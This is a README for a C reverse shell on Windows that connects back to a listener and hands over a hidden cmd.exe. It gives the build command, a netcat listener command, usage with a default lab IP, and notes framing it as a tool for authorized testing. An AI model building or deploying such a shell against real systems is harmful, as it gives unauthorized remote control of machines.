# Reverse Shell Program in C

A minimal Windows reverse shell: `reverse_shell.c` connects back to a
listener and attaches `cmd.exe` standard input/output/error to the socket.

> Educational use only. Run only on systems you own or have explicit written
> permission to test.

## How it works

1. `WSAStartup` initializes Winsock.
2. `WSASocketA` creates a TCP socket.
3. `WSAConnect` connects to the supplied host and port.
4. `CreateProcessA` launches `cmd.exe` hidden with `STARTF_USESTDHANDLES`
   pointing at the socket.
5. The program waits for `cmd.exe` to exit, then closes handles and sockets.

## Build

```bash
# MinGW-w64 cross-compile
x86_64-w64-mingw32-gcc -Wall -Wextra -O2 -std=c11 -o reverse_shell.exe reverse_shell.c -lws2_32
```

On Windows with MSYS2/MinGW use `gcc` instead of `x86_64-w64-mingw32-gcc`.

## Usage

```bash
# Listener (Linux, for example with netcat)
nc -lvnp 1234

# Target (Windows)
reverse_shell.exe <host> <port>
```

If omitted, the defaults are `192.168.1.57:1234`. Override them on the
command line for your lab.

## Security notes

- **No authentication and no encryption.** Anyone who can connect to the
  listener gets an interactive `cmd.exe`.
- The shell runs with the privileges of the user that launches
  `reverse_shell.exe`.
- The program shows a `MessageBoxA` before connecting, making it unsuitable
  for covert use and obvious in a lab.
- Do not expose the listener to the internet. Use an isolated network or a
  VPN with access controls.

## Troubleshooting

- **`WSAConnect failed`**: verify the listener is running, the host/port are
  correct, and the firewall allows the connection.
- **`CreateProcess failed`**: confirm `cmd.exe` is available and that
  standard handles can be inherited.
- **No prompt**: some interactive programs behave poorly over a raw socket;
  try simple commands such as `whoami` and `dir`.
